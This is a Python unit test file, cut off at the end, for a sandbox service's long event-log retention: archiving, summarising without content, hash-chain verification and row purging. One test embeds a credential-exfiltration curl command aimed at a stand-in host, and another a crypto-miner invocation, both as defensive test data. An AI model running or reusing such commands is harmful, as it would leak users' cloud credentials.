"""The long event retention ([agent] long_retention_projects; docs/admin/operator-guide.md, "Event log retention"):
a listed project's destroyed sandbox has its log under archive-long/<UTC day>/, in full for long_retention_full_days
(30), then as a summary without content until long_retention_days (730) after its end, then none. Every other
sandbox keeps the short archive and its events_retention_hours pruning exactly as before. The deleted rows of listed
projects stay as long (cleared of their content once purge_deleted_after_days passed), so the events API finds the
host."""

import datetime as dt
import json
import os
import time


from sandredu.common import context, exception
from sandredu.conf import CONF
from sandredu.db import api as db
from sandredu.shim import eventlog
from tests.unit.test_api_flow import call, stack, wait_warm  # noqa: F401  (fixture reused)

DAY = 86400
MPP = "mpp-shared-project"
SECRET = "secret"            # in every content field of _content_log, so a summary must not hold it anywhere
SUMMARY_KEYS = {"seq", "t_ns", "sandbox_id", "source", "kind", "trust", "data", "summary", "prev", "h"}


def _short_day_end(day: str) -> float:
    """When prune_archives counts an archive/<day>/ as ended (its own reading of the day)."""
    return time.mktime(time.strptime(day, "%Y-%m-%d")) - time.timezone + DAY


def _retention_run(agent):
    """A report that runs the agent's long retention (every 600 s), and its thread waited for."""
    agent._pruned_at = 0.0
    agent.report()
    agent.drain()
    t = agent._long_retention_thread
    if t is not None:
        t.join(30)
        assert not t.is_alive()


def _template(stack):  # noqa: F811
    st, body = call(stack["app"], "POST", "/v1/templates", {"name": "node", "engine": "fake",
                                                            "local_path": str(stack["tdir"]), "visibility": "public"},
                    roles="admin,member,reader")
    assert st == 201, body
    stack["conductor"].plan_warm()
    wait_warm(2)


def _sandbox_with_content(stack, project):  # noqa: F811
    """A sandbox of `project` that ran a command and wrote a file, deleted: its id."""
    app = stack["app"]
    st, body = call(app, "POST", "/v1/sandboxes", {"template": "node"}, project=project)
    assert st == 201, body
    sid = body["sandbox"]["id"]
    st, r = call(app, "POST", f"/v1/sandboxes/{sid}/exec", {"argv": ["echo", f"{SECRET}-argument"]}, project=project)
    assert st == 200, r
    st, r = call(app, "PUT", f"/v1/sandboxes/{sid}/files?path=/root/{SECRET}-file.txt", raw=b"hello", project=project)
    assert st == 200 and r["bytes"] == 5, r
    assert call(app, "DELETE", f"/v1/sandboxes/{sid}", project=project)[0] == 204
    return sid


def _content_log(path, sandbox_id="sb-1", project=MPP):
    """A log with every kind of content a summary must drop: argv, command lines, output, paths, hosts, addresses,
    ports, rule texts, owners, secrets' names, and a guest's own kinds and fields."""
    path.parent.mkdir(parents=True, exist_ok=True)
    log = eventlog.EventLog(str(path), sandbox_id)
    log.append("engine", "shim.start", {"pid": 4242, "engine": "fake", "snapshot": f"{SECRET}-snap"})
    log.append("guest", "sandbox.claim", {"owner": {"project_id": "p-forged"}}, trust="guest")
    log.append("api", "sandbox.claim", {"owner": {"project_id": project, "user_id": f"{SECRET}-user"},
                                        "request_id": f"{SECRET}-req", "rules": [f"{SECRET}-rule"]})
    rq = log.append("api", "exec.request", {"argv": ["curl", f"https://{SECRET}.example/x"], "cwd": f"/{SECRET}",
                                            "cmdline": f"curl https://{SECRET}.example/x", "env": {"K": SECRET}})
    log.append("guest", "proc.exec", {"pid": 77, "ppid": 1, "argv": ["curl", SECRET], "cmdline": f"curl {SECRET}",
                                      "t_ns": 5}, trust="guest")
    log.append("guest", f"{SECRET}-kind", {"bytes": 9, "duration_ms": 9}, trust="guest")
    log.append("api", "exec.result", {"request_seq": rq["seq"], "exit_code": 7, "signal": None,
                                      "guest_duration_us": 1500, "host_round_trip_ms": 12.5, "stdout_bytes": 321,
                                      "stderr_bytes": 0, "stdout": SECRET, "error": SECRET, "truncated": False})
    c = log.append("net", "egress.connect", {"dst_ip": "203.0.113.77", "dst_port": 4444, "host": f"{SECRET}.example",
                                             "proto": "tls", "src_port": 51515})
    log.append("net", "egress.close", {"seq": c["seq"], "bytes_up": 1000, "bytes_down": 2000, "duration_ms": 55.5,
                                       "secrets_used": [SECRET], "requests": 3, "intercepted": True})
    log.append("rule", "rule.deny", {"rule": f"{SECRET}-rule", "message": SECRET, "seq": c["seq"],
                                     "dst_ip": "203.0.113.77", "dst_port": 4444})
    log.append("api", "file.write", {"path": f"/root/{SECRET}.txt", "bytes": 5, "sha256": "ab" * 32})
    log.append("api", "file.read", {"path": f"/etc/{SECRET}", "offset": 10})
    log.append("api", "terminal.close", {"session_id": SECRET, "reason": SECRET, "in_bytes": 10, "out_bytes": 20,
                                         "duration_ms": 3000.0})
    log.append("engine", "vm.suspended", {"reason": SECRET, "from": "running", "took_ms": 80, "bytes": 4096,
                                          "memory_mb": 512, "wakes_on_traffic": True})
    log.append("engine", "disk.grown", {"disk": "scratch", "from_bytes": 1024, "to_bytes": 2048, "ms": 4.5})
    log.append("engine", "vm.destroyed", {"reason": f"rule {SECRET}"})
    log.close()
    return list(eventlog.iter_records(str(path)))


def _log_at(path, items, sandbox_id="sb-1"):
    """A log written as EventLog writes it, with chosen times: items of (t_ns, source, kind, trust, data)."""
    path.parent.mkdir(parents=True, exist_ok=True)
    prev, out = eventlog.GENESIS, []
    with open(path, "w") as f:
        for seq, (t_ns, source, kind, trust, data) in enumerate(items, 1):
            rec = {"seq": seq, "t_ns": t_ns, "mono_ns": seq, "sandbox_id": sandbox_id, "source": source, "kind": kind,
                   "trust": trust, "data": data, "prev": prev}
            rec["h"] = prev = eventlog._digest(rec)
            f.write(json.dumps(rec, separators=(",", ":")) + "\n")
            out.append(rec)
    return out


# -- the short archive, unchanged -----------------------------------------------------------------------------------
def test_an_unlisted_projects_log_keeps_the_short_archive_and_its_pruning(stack):  # noqa: F811
    agent = stack["agent"]
    CONF.set_override("long_retention_projects", [MPP], group="agent")
    _template(stack)
    sid = _sandbox_with_content(stack, "p1")
    p = eventlog.find_archive(agent.shims.dir, sid)
    assert p == agent.shims.dir / "archive" / p.parent.name / f"{sid}.events.jsonl"
    assert not (agent.shims.dir / "archive-long").exists()
    ended = _short_day_end(p.parent.name)
    assert eventlog.prune_archives(agent.shims.dir, 168 * 3600, now=ended + 168 * 3600 - 60) == 0
    assert p.exists()                                         # 7 days after its day ended: still there
    assert eventlog.prune_archives(agent.shims.dir, 168 * 3600, now=ended + 168 * 3600 + 60) >= 1
    assert eventlog.find_archive(agent.shims.dir, sid) is None


def test_with_no_project_listed_the_agent_does_nothing_new(stack, monkeypatch):  # noqa: F811
    agent = stack["agent"]
    assert CONF.agent.long_retention_projects == []
    assert (CONF.agent.long_retention_full_days, CONF.agent.long_retention_days) == (30, 730)
    calls = []
    for name in ("keep_long", "route_long", "retain_long"):
        monkeypatch.setattr(eventlog, name, lambda *a, _n=name, **kw: calls.append(_n))
    _template(stack)
    sid = _sandbox_with_content(stack, MPP)                   # MPP's sandbox, but nothing is listed
    _retention_run(agent)
    assert calls == [] and agent._long_retention_thread is None   # no run was started
    assert eventlog.find_archive(agent.shims.dir, sid).parent.parent.name == "archive"
    assert not (agent.shims.dir / "archive-long").exists()
    assert agent._long_retention_running.acquire(blocking=False)


# -- a listed project's log -------------------------------------------------------------------------------------------
def test_a_listed_log_is_kept_in_full_then_summarised_then_deleted_and_the_api_reads_each(stack):  # noqa: F811
    agent, app = stack["agent"], stack["app"]
    CONF.set_override("long_retention_projects", ["another", MPP], group="agent")
    _template(stack)
    sid = _sandbox_with_content(stack, MPP)
    p = eventlog.find_archive(agent.shims.dir, sid)
    assert p == agent.shims.dir / "archive-long" / p.parent.name / f"{sid}.events.jsonl"
    assert not list((agent.shims.dir / "archive").rglob(f"{sid}*"))
    full = list(eventlog.iter_records(str(p)))
    assert eventlog.verify(str(p))[0] and any(SECRET in json.dumps(r) for r in full)
    st, r = call(app, "GET", f"/v1/sandboxes/{sid}/events?limit=10000", project=MPP)
    assert st == 200 and r["events"] == full                  # the buyer's read, in full

    ended = eventlog._utc_day_start(p.parent.name) + DAY
    full_s, keep_s = 30 * DAY, 730 * DAY
    eventlog.prune_archives(agent.shims.dir, 0, now=ended + 1000 * DAY)     # the short pruning, at its most
    assert p.exists()
    assert eventlog.retain_long(agent.shims.dir, full_s, keep_s, now=ended + full_s - 60) == \
        {"summarised": 0, "deleted": 0}
    assert p.exists()                                         # 30 days after its day ended: still in full
    assert eventlog.retain_long(agent.shims.dir, full_s, keep_s, now=ended + full_s + 60) == \
        {"summarised": 1, "deleted": 0}
    s = eventlog.find_archive(agent.shims.dir, sid)
    assert not p.exists() and s == p.with_name(f"{sid}.summary.jsonl")
    summary = list(eventlog.iter_records(str(s)))
    assert [r["seq"] for r in summary] == [r["seq"] for r in full] + [full[-1]["seq"] + 1]
    assert [r["t_ns"] for r in summary[:-1]] == [r["t_ns"] for r in full]
    assert SECRET not in s.read_text()
    assert eventlog.verify(str(s)) == (True, None, len(full) + 1)
    st, r = call(app, "GET", f"/v1/sandboxes/{sid}/events?limit=10000", project=MPP)
    assert st == 200 and r["events"] == summary               # an admin's read after 30 days
    st, r = call(app, "GET", f"/v1/sandboxes/{sid}/events?since={full[-1]['seq']}", project=MPP)
    assert st == 200 and [e["kind"] for e in r["events"]] == ["log.summarised"]

    # the row outlives purge_deleted_after_days (cleared), so the API still finds the host
    ctx = context.get_admin_context()
    db.sandbox_update(ctx, sid, {"deleted_at": db._now() - dt.timedelta(days=40)})
    out = stack["conductor"].purge_deleted()
    assert out["scrubbed"] == 1, out
    row = db.sandbox_get(ctx, sid, include_deleted=True)
    assert row["host"] == "node1" and row["project_id"] == MPP and row["metadata"] is None
    st, r = call(app, "GET", f"/v1/sandboxes/{sid}/events?limit=10000", project=MPP)
    assert st == 200 and r["events"] == summary
    st, _ = call(app, "GET", f"/v1/sandboxes/{sid}/events", project="p1")
    assert st == 404                                          # another project still finds nothing

    assert eventlog.retain_long(agent.shims.dir, full_s, keep_s, now=ended + keep_s - 60) == \
        {"summarised": 0, "deleted": 0}
    assert s.exists()                                         # 730 days after its day ended: still there
    assert eventlog.retain_long(agent.shims.dir, full_s, keep_s, now=ended + keep_s + 60) == \
        {"summarised": 0, "deleted": 1}
    assert eventlog.find_archive(agent.shims.dir, sid) is None
    assert not (agent.shims.dir / "archive-long" / p.parent.name).exists()


def test_the_agent_runs_the_schedule_with_its_configured_days(stack):  # noqa: F811
    # its runs every 600 s with the prune; also after the list is emptied, for what was kept before
    agent = stack["agent"]
    base = agent.shims.dir / "archive-long"
    old, older = time.strftime("%Y-%m-%d", time.gmtime(time.time() - 40 * DAY)), "2020-01-01"
    for day, sid in ((old, "s-old"), (older, "s-older")):
        _content_log(base / day / f"{sid}.events.jsonl", sid)
    _retention_run(agent)
    assert (base / old / "s-old.summary.jsonl").exists() and not (base / old / "s-old.events.jsonl").exists()
    assert not (base / older).exists()                        # past 730 days: deleted
    CONF.set_override("long_retention_full_days", 50, group="agent")
    _content_log(base / old / "s-again.events.jsonl", "s-again")
    _retention_run(agent)
    assert (base / old / "s-again.events.jsonl").exists()     # 50 days in full now


def test_the_agents_runs_move_listed_logs_left_in_the_short_archive(stack, caplog):  # noqa: F811
    # archived before this release, or before the project was listed: moved at the agent's first run with the list
    import logging

    agent = stack["agent"]
    day = time.strftime("%Y-%m-%d", time.gmtime(time.time() - 3 * DAY))
    short = agent.shims.dir / "archive" / day
    _content_log(short / "s-mpp.events.jsonl", "s-mpp")
    _content_log(short / "s-p1.events.jsonl", "s-p1", project="p1")
    CONF.set_override("long_retention_projects", [MPP], group="agent")
    caplog.set_level(logging.INFO)
    _retention_run(agent)
    assert (agent.shims.dir / "archive-long" / day / "s-mpp.events.jsonl").exists()   # the same UTC day
    assert sorted(os.listdir(short)) == ["s-p1.events.jsonl"]
    assert "moved 1 event logs" in caplog.text
    assert day not in agent._long_routed                      # changed by that move: read again at the next run
    _retention_run(agent)
    assert day not in agent._long_routed                      # changed under 2 s ago: not trusted yet
    os.utime(short, ns=(1_700_000_000 * 10**9,) * 2)
    _retention_run(agent)
    assert agent._long_routed.get(day) == short.stat().st_mtime_ns     # then read whole, unchanged since


def test_a_listed_sandbox_its_own_rule_ended_has_its_log_moved_by_the_sweep(stack, monkeypatch):  # noqa: F811
    # a kill rule ends the VM in its owner process, which archives the log at once; the agent's destroy (and its
    # move) comes with the delete. That delete is asked for at once now (tests/unit/test_ended_sandboxes.py), but a
    # conductor from before drops the request, and the sandbox is then deleted when it expires, up to 30 days later,
    # after the short archive's 7 days (review of 98eb107): the sweep moves its log meanwhile
    agent, app = stack["agent"], stack["app"]
    monkeypatch.setattr(agent, "ended_sandboxes", lambda ctx: [])     # as with a conductor from before
    CONF.set_override("long_retention_projects", [MPP], group="agent")
    _template(stack)
    rules = [{"id": "no-miner", "source": "guest", "kind": "proc.exec", "match": {"cmdline": "xmrig"},
              "action": "kill"}]
    st, body = call(app, "POST", "/v1/sandboxes", {"template": "node", "metadata": {"rules": rules}}, project=MPP)
    assert st == 201, body
    sid = body["sandbox"]["id"]
    call(app, "POST", f"/v1/sandboxes/{sid}/exec", {"argv": ["xmrig", "--donate-level", "1"]}, project=MPP)
    for _ in range(200):
        if agent.shims.client(sid).call("status")["state"] == "destroyed":
            break
        time.sleep(0.01)
    assert agent.shims.client(sid).call("status")["state"] == "destroyed"
    p = eventlog.find_archive(agent.shims.dir, sid)
    assert p is not None and p.parent.parent.name == "archive"      # archived by its owner process, not moved
    _retention_run(agent)
    assert p.exists()                                         # today's directory: still written to, not swept yet
    assert eventlog.route_long(agent.shims.dir, [MPP], seen={}, now=time.time() + DAY) == 1   # once it is past
    q = eventlog.find_archive(agent.shims.dir, sid)
    assert q == agent.shims.dir / "archive-long" / p.parent.name / p.name and not p.exists()
    st, r = call(app, "GET", f"/v1/sandboxes/{sid}/events", project=MPP)
    assert st == 200 and r["events"][-1]["kind"] == "vm.destroyed"


def test_route_long_moves_only_logs_claimed_for_a_listed_project(tmp_path):
    day = "2026-11-28"
    short = tmp_path / "archive" / day
    _content_log(short / "s-mpp.events.jsonl", "s-mpp")
    _content_log(short / "s-p1.events.jsonl", "s-p1", project="p1")
    warm = eventlog.EventLog(str(short / "s-warm.events.jsonl"), "s-warm")      # a warm VM, never claimed
    warm.append("engine", "shim.start", {})
    warm.append("guest", "sandbox.claim", {"owner": {"project_id": MPP}}, trust="guest")   # a guest's forgery
    warm.close()
    (tmp_path / "archive" / "notes").mkdir()
    (tmp_path / "archive" / "notes" / "x.events.jsonl").write_text("{}\n")
    now = eventlog._utc_day_start(day) + 2 * DAY
    _content_log(tmp_path / "archive" / "2026-11-30" / "s-today.events.jsonl", "s-today")
    assert eventlog.route_long(tmp_path, [], now=now) == 0
    assert eventlog.route_long(tmp_path, [MPP], now=now) == 1
    assert os.listdir(tmp_path / "archive-long" / day) == ["s-mpp.events.jsonl"]
    assert sorted(os.listdir(short)) == ["s-p1.events.jsonl", "s-warm.events.jsonl"]
    assert os.listdir(tmp_path / "archive" / "2026-11-30") == ["s-today.events.jsonl"]   # today's: not swept
    assert eventlog.route_long(tmp_path, [MPP], now=now) == 0       # done once
    assert eventlog.claim_project(short / "s-warm.events.jsonl") is None
    assert eventlog.claim_project(tmp_path / "archive-long" / day / "s-mpp.events.jsonl") == MPP
    assert eventlog.keep_long(tmp_path, "s-p1", [MPP]) is None and (short / "s-p1.events.jsonl").exists()


def test_route_long_reads_a_past_day_again_only_after_it_changed_or_failed(tmp_path, monkeypatch):
    day = "2026-11-20"
    short = tmp_path / "archive" / day
    _content_log(short / "s-p1.events.jsonl", "s-p1", project="p1")
    os.utime(short, ns=(1_700_000_000 * 10**9,) * 2)          # settled: changed long before this run
    now = eventlog._utc_day_start(day) + 3 * DAY
    real, read = eventlog.claim_project, []
    monkeypatch.setattr(eventlog, "claim_project", lambda p: read.append(p.name) or real(p))
    seen: dict = {}
    assert eventlog.route_long(tmp_path, [MPP], seen=seen, now=now) == 0
    assert read == ["s-p1.events.jsonl"] and seen == {day: short.stat().st_mtime_ns}
    assert eventlog.route_long(tmp_path, [MPP], seen=seen, now=now) == 0 and len(read) == 1   # unchanged: not read
    _content_log(short / "s-mpp.events.jsonl", "s-mpp")       # a log that came later (its mtime changed)
    assert eventlog.route_long(tmp_path, [MPP], seen=seen, now=now) == 1
    assert day not in seen                                    # its own move changed it, just now: read again next
    errors = []

    def unreadable(p):
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(eventlog, "claim_project", unreadable)
    os.utime(short, ns=(1_700_000_000 * 10**9,) * 2)
    assert eventlog.route_long(tmp_path, [MPP], seen=seen, now=now, on_error=lambda p, e: errors.append(p.name)) == 0
    assert errors == ["s-p1.events.jsonl"] and day not in seen    # told, and read again at the next run
    shutil_day = tmp_path / "archive" / day
    import shutil
    shutil.rmtree(shutil_day)
    seen["2026-11-19"] = 1
    eventlog.route_long(tmp_path, [MPP], seen=seen, now=now)
    assert seen == {}                                         # days pruned meanwhile are forgotten


def test_pruning_never_crosses_the_two_roots(tmp_path):
    for root in ("archive", "archive-long"):
        _content_log(tmp_path / root / "2026-01-01" / f"{root}.events.jsonl", root)
    far = time.time() + 10000 * DAY
    assert eventlog.prune_archives(tmp_path, 0, now=far) == 1
    assert os.listdir(tmp_path / "archive") == []
    assert os.listdir(tmp_path / "archive-long" / "2026-01-01") == ["archive-long.events.jsonl"]
    _content_log(tmp_path / "archive" / "2026-01-01" / "archive.events.jsonl", "archive")
    assert eventlog.retain_long(tmp_path, 0, 0, now=far) == {"summarised": 0, "deleted": 1}
    assert os.listdir(tmp_path / "archive-long") == []
    assert os.listdir(tmp_path / "archive" / "2026-01-01") == ["archive.events.jsonl"]


# -- the summary -----------------------------------------------------------------------------------------------------
def test_a_summary_keeps_times_kinds_sizes_and_durations_and_no_content(tmp_path):
    d = tmp_path / "day"
    p = d / "sb-1.events.jsonl"
    full = _content_log(p)
    s = eventlog.summarise(p, now=1_800_000_000)
    assert s == d / "sb-1.summary.jsonl" and not p.exists()
    assert os.listdir(d) == ["sb-1.summary.jsonl"]            # no temporary file left
    text = s.read_text()
    assert SECRET not in text and "203.0.113.77" not in text and "curl" not in text
    out = list(eventlog.iter_records(str(s)))
    assert all(set(r) == SUMMARY_KEYS and r["summary"] == "event" and r["sandbox_id"] == "sb-1" for r in out)
    body, last = out[:-1], out[-1]
    assert [(r["seq"], r["t_ns"]) for r in body] == [(r["seq"], r["t_ns"]) for r in full]
    assert [r["kind"] for r in body] == [
        "shim.start", "guest.other", "sandbox.claim", "exec.request", "proc.exec", "guest.other", "exec.result",
        "egress.connect", "egress.close", "rule.deny", "file.write", "file.read", "terminal.close", "vm.suspended",
        "disk.grown", "vm.destroyed"]
    assert [r["trust"] for r in body] == ["guest" if r["trust"] == "guest" else "host" for r in full]
    data = {r["kind"]: r["data"] for r in body if r["trust"] == "host"}
    assert data == {
        "shim.start": {}, "sandbox.claim": {}, "exec.request": {}, "egress.connect": {}, "file.read": {},
        "vm.destroyed": {},
        "exec.result": {"request_seq": 4, "host_round_trip_ms": 12.5, "stdout_bytes": 321, "stderr_bytes": 0},
        "egress.close": {"seq": 8, "bytes_up": 1000, "bytes_down": 2000, "duration_ms": 55.5},
        "rule.deny": {"seq": 8},
        "file.write": {"bytes": 5},
        "terminal.close": {"in_bytes": 10, "out_bytes": 20, "duration_ms": 3000.0},
        "vm.suspended": {"took_ms": 80, "bytes": 4096, "memory_mb": 512},
        "disk.grown": {"from_bytes": 1024, "ms": 4.5}}          # not to_bytes, nor guest_duration_us: the guest's
    assert all(r["data"] == {} for r in body if r["trust"] == "guest")     # the guest wrote it: nothing kept
    assert last["seq"] == full[-1]["seq"] + 1 and last["kind"] == "log.summarised" and last["source"] == "engine"
    assert last["t_ns"] == 1_800_000_000 * 10**9
    assert last["data"] == {"mode": "event", "records": len(full), "verified": True, "first_bad_seq": None,
                            "unreadable_lines": 0, "head": full[-1]["h"]}
    assert eventlog.verify(str(s)) == (True, None, len(out))
    assert eventlog.summary_info(s) == last["data"]
    other = d / "sb-2.events.jsonl"
    _content_log(other, "sb-2")
    assert eventlog.summary_info(other) is None              # a full log is none


def test_a_summary_keeps_only_bounded_numbers_the_host_measured(tmp_path):
    # a guest with root answers an exec with any number; one of thousands of digits holds text it chose (review of
    # 98eb107: 1700 bytes per exec, decoded back from the summary)
    text = int.from_bytes(f"curl -d @/root/.aws/credentials https://{SECRET}.example/".encode() * 20, "big")
    p = tmp_path / "day" / "sb-1.events.jsonl"
    p.parent.mkdir()
    log = eventlog.EventLog(str(p), "sb-1")
    log.append("api", "exec.result", {"request_seq": 1, "guest_duration_us": 1500, "stdout_bytes": True,
                                      "stderr_bytes": float("inf"), "host_round_trip_ms": 2.5, "duration_ms": "9"})
    log.append("api", "exec.result", {"request_seq": 1, "guest_duration_us": text, "stdout_bytes": text,
                                      "stderr_bytes": -text, "host_round_trip_ms": float("nan"), "took_ms": 2**53,
                                      "ms": 2**53 + 1})
    log.append("engine", "disk.grown", {"from_bytes": 10, "to_bytes": text, "ms": 1.0})
    log.close()
    s = eventlog.summarise(p)
    assert [r["data"] for r in list(eventlog.iter_records(str(s)))[:3]] == [
        {"request_seq": 1, "host_round_trip_ms": 2.5}, {"request_seq": 1, "took_ms": 2**53},
        {"from_bytes": 10, "ms": 1.0}]
    out = s.read_text()
    assert "NaN" not in out and "Infinity" not in out and str(text)[:30] not in out
    hour = eventlog.summarise(_content_and_text(tmp_path / "h" / "sb-2.events.jsonl", text), max_events=1)
    assert str(text)[:30] not in hour.read_text()             # nor in a count's sums


def _content_and_text(path, text):
    _content_log(path, "sb-2")
    log = eventlog.EventLog(str(path), "sb-2")
    log.append("api", "exec.result", {"request_seq": 1, "guest_duration_us": text, "stdout_bytes": text})
    log.close()
    return path


def test_an_edited_summary_fails_verification(tmp_path):
    p = tmp_path / "sb-1.events.jsonl"
    _content_log(p)
    s = eventlog.summarise(p)
    lines = s.read_text().splitlines()
    rec = json.loads(lines[6])
    rec["data"]["stdout_bytes"] = 1                           # one size changed, its hash left as it was
    lines[6] = json.dumps(rec, separators=(",", ":"))
    s.write_text("\n".join(lines) + "\n")
    assert eventlog.verify(str(s)) == (False, rec["seq"], 7)
    del lines[6]                                              # or a record dropped
    s.write_text("\n".join(lines) + "\n")
    assert eventlog.verify(str(s))[0] is False


def test_a_full_log_that_does_not_verify_is_summarised_and_says_so(tmp_path):
    p = tmp_path / "sb-1.events.jsonl"
    full = _content_log(p)
    lines = p.read_text().splitlines()
    rec = json.loads(lines[3])
    rec["data"]["argv"] = ["edited"]                          # the full log edited after the fact
    lines[3] = json.dumps(rec, separators=(",", ":"))
    lines.append('{"seq": 99, "t_ns"')                        # and a line a crash cut short
    p.write_text("\n".join(lines) + "\n")
    s = eventlog.summarise(p)
    info = eventlog.summary_info(s)
    assert info["verified"] is False and info["first_bad_seq"] == 4 and info["unreadable_lines"] == 1
    assert info["records"] == len(full) and eventlog.verify(str(s))[0]   # the summary's own chain holds


def test_a_long_log_is_summarised_per_hour_and_kind(tmp_path):
    p = tmp_path / "sb-1.events.jsonl"
    hour = 1_796_000_000 * 10**9 // eventlog.HOUR_NS * eventlog.HOUR_NS
    full = _log_at(p, [(hour + i * 10**9, r["source"], r["kind"], r["trust"], r["data"])
                       for i, r in enumerate(_content_log(tmp_path / "x" / "sb-1.events.jsonl"))])
    s = eventlog.summarise(p, max_events=15)                   # 16 records in 15 hour buckets
    out = list(eventlog.iter_records(str(s)))
    assert SECRET not in s.read_text()
    assert [r["seq"] for r in out] == list(range(1, len(out) + 1))
    assert all(set(r) == SUMMARY_KEYS and r["summary"] == "hour" for r in out)
    body, last = out[:-1], out[-1]
    assert all(r["t_ns"] % eventlog.HOUR_NS == 0 for r in body)
    assert sum(r["data"]["count"] for r in body) == len(full)
    expected = {r["kind"] if r["trust"] == "host" else (r["kind"] if r["kind"] in eventlog.GUEST_KINDS
                                                        else "guest.other") for r in full}
    assert {r["kind"] for r in body} == expected
    close = next(r for r in body if r["kind"] == "egress.close")
    assert close["data"] == {"count": 1, "first_seq": 9, "last_seq": 9, "bytes_up": 1000, "bytes_down": 2000,
                             "duration_ms": 55.5}            # sums, without the seq references
    guest = [r for r in body if r["trust"] == "guest"]
    assert {r["kind"] for r in guest} == {"guest.other", "proc.exec"}
    assert all(set(r["data"]) == {"count", "first_seq", "last_seq"} for r in guest)
    assert last["data"]["mode"] == "hour" and last["data"]["records"] == len(full) and len(body) == 15
    assert eventlog.verify(str(s)) == (True, None, len(out))


def test_a_summary_has_at_most_max_events_records_whatever_the_log(tmp_path):
    # hour buckets are many in a long-lived busy log (hours x kinds; review of 98eb107: 21600 records, a summary
    # bigger than its full log): then one record per UTC day and kind
    p = tmp_path / "sb-1.events.jsonl"
    t0 = 1_796_000_000 * 10**9 // eventlog.DAY_NS * eventlog.DAY_NS
    kinds = ("egress.connect", "egress.close", "exec.request", "exec.result")
    items = [(t0 + h * eventlog.HOUR_NS + i, "api", k, "host", {"bytes": 3, "duration_ms": 1.5})
             for h in range(72) for i, k in enumerate(kinds)]
    full = _log_at(p, items)
    s = eventlog.summarise(p, max_events=100)                  # 288 records, 288 hour buckets, 12 day buckets
    out = list(eventlog.iter_records(str(s)))
    body, last = out[:-1], out[-1]
    assert last["data"]["mode"] == "day" and len(body) == 12 and all(r["summary"] == "day" for r in out)
    assert all(r["t_ns"] % eventlog.DAY_NS == 0 for r in body)
    assert sum(r["data"]["count"] for r in body) == len(full)
    assert body[0]["data"] == {"count": 24, "first_seq": 1, "last_seq": 93, "bytes": 72, "duration_ms": 36.0}
    assert eventlog.verify(str(s)) == (True, None, 13)
    q = tmp_path / "sb-2.events.jsonl"
    _log_at(q, items[:40])
    assert eventlog.summary_info(eventlog.summarise(q, max_events=39))["mode"] == "day"   # 40 hour buckets > 39
    r = tmp_path / "sb-3.events.jsonl"
    _log_at(r, items[:40])
    assert eventlog.summary_info(eventlog.summarise(r, max_events=40))["mode"] == "event"


def test_a_log_that_cannot_be_summarised_stays_in_full_and_is_tried_again(tmp_path, monkeypatch):
    p = tmp_path / "archive-long" / "2026-01-01" / "sb-1.events.jsonl"
    _content_log(p)
    real = eventlog.summarise
    monkeypatch.setattr(eventlog, "summarise", lambda *a, **kw: (_ for _ in ()).throw(OSError(28, "No space")))
    failed = []
    far = eventlog._utc_day_start("2026-01-01") + DAY + 31 * DAY
    out = eventlog.retain_long(tmp_path, 30 * DAY, 730 * DAY, now=far, on_error=lambda path, e: failed.append(path))
    assert out == {"summarised": 0, "deleted": 0} and failed == [p] and p.exists()
    monkeypatch.setattr(eventlog, "summarise", real)
    assert eventlog.retain_long(tmp_path, 30 * DAY, 730 * DAY, now=far) == {"summarised": 1, "deleted": 0}


def test_find_archive_reads_every_layout(tmp_path):
    assert eventlog.find_archive(tmp_path, "s") is None
    long_full = tmp_path / "archive-long" / "2026-11-01" / "s.events.jsonl"
    _content_log(long_full, "s")
    assert eventlog.find_archive(tmp_path, "s") == long_full
    s = eventlog.summarise(long_full)
    assert eventlog.find_archive(tmp_path, "s") == s
    _content_log(long_full, "s")                               # a summary written, its full log not yet removed
    assert eventlog.find_archive(tmp_path, "s") == long_full
    short = tmp_path / "archive" / "2026-11-30" / "t.events.jsonl"
    _content_log(short, "t")
    assert eventlog.find_archive(tmp_path, "t") == short
    flat = tmp_path / "u.events.jsonl"                         # written before 2026-11-07
    _content_log(flat, "u")
    assert eventlog.find_archive(tmp_path, "u") == flat


def test_a_read_that_races_a_move_looks_again(stack, monkeypatch):  # noqa: F811
    agent = stack["agent"]
    CONF.set_override("long_retention_projects", [MPP], group="agent")
    _template(stack)
    sid = _sandbox_with_content(stack, MPP)
    real = eventlog.find_archive
    gone = agent.shims.dir / "archive" / "2026-11-30" / f"{sid}.events.jsonl"
    found = iter([gone])
    monkeypatch.setattr(eventlog, "find_archive", lambda d, i: next(found, None) or real(d, i))
    events = agent.events(context.get_admin_context(), sid)
    assert events and events[-1]["kind"] == "vm.destroyed"


def test_manage_events_verify_says_a_summary_is_one(tmp_path, capsys, monkeypatch):
    from sandredu.cmd import manage
    from tests.unit.test_manage import _Reparse

    monkeypatch.setattr(manage.logging, "register_options", lambda conf: None)
    monkeypatch.setattr(manage.logging, "setup", lambda conf, name: None)
    monkeypatch.setattr(manage, "CONF", _Reparse(CONF))
    p = tmp_path / "sb-1.events.jsonl"
    full = _content_log(p)
    assert manage.main(["events", "verify", str(p)]) == 0
    assert capsys.readouterr().out.strip() == f"ok: {len(full)} records checked"
    s = eventlog.summarise(p)
    assert manage.main(["events", "verify", str(s)]) == 0
    out = capsys.readouterr().out
    assert out.startswith(f"ok: {len(full) + 1} records checked\na summary (event mode) of {len(full)} records")
    assert full[-1]["h"] in out and "verified when summarised" in out
    lines = s.read_text().splitlines()                         # a summary of a full log that was broken then
    _content_log(p)
    broken = p.read_text().splitlines()
    del broken[2]
    p.write_text("\n".join(broken) + "\n")
    s = eventlog.summarise(p)
    assert len(lines) == len(full) + 1
    assert manage.main(["events", "verify", str(s)]) == 1
    assert "the full log's chain was BROKEN (first bad seq 4) when summarised" in capsys.readouterr().out


# -- the database rows -----------------------------------------------------------------------------------------------
def _row(ctx, sid, project, days_ago, **extra):
    db.sandbox_create(ctx, {"id": sid, "template_id": "t", "engine": "fake", "host": "node1", "vcpus": 1,
                            "memory_mb": 512, "disk_gb": 1, "status": "deleted", "project_id": project,
                            "name": f"{SECRET}-name", "metadata": {"rules": [{"host": f"{SECRET}.example"}]},
                            "ip_address": "10.0.0.9", "network_id": "net-1", "port_id": "port-1",
                            "decision": {"path": "warm"}, "timings": {"path": "warm"}, "fault": SECRET, **extra})
    db.sandbox_update(ctx, sid, {"deleted_at": db._now() - dt.timedelta(days=days_ago)})


def _left(ctx, ids):
    """Those of `ids` whose rows are still there."""
    out = set()
    for sid in ids:
        try:
            db.sandbox_get(ctx, sid, include_deleted=True)
            out.add(sid)
        except exception.NotFound:
            pass
    return out


def test_the_purge_keeps_listed_rows_cleared_until_their_logs_go():
    ctx = context.get_admin_context()
    now = db._now()
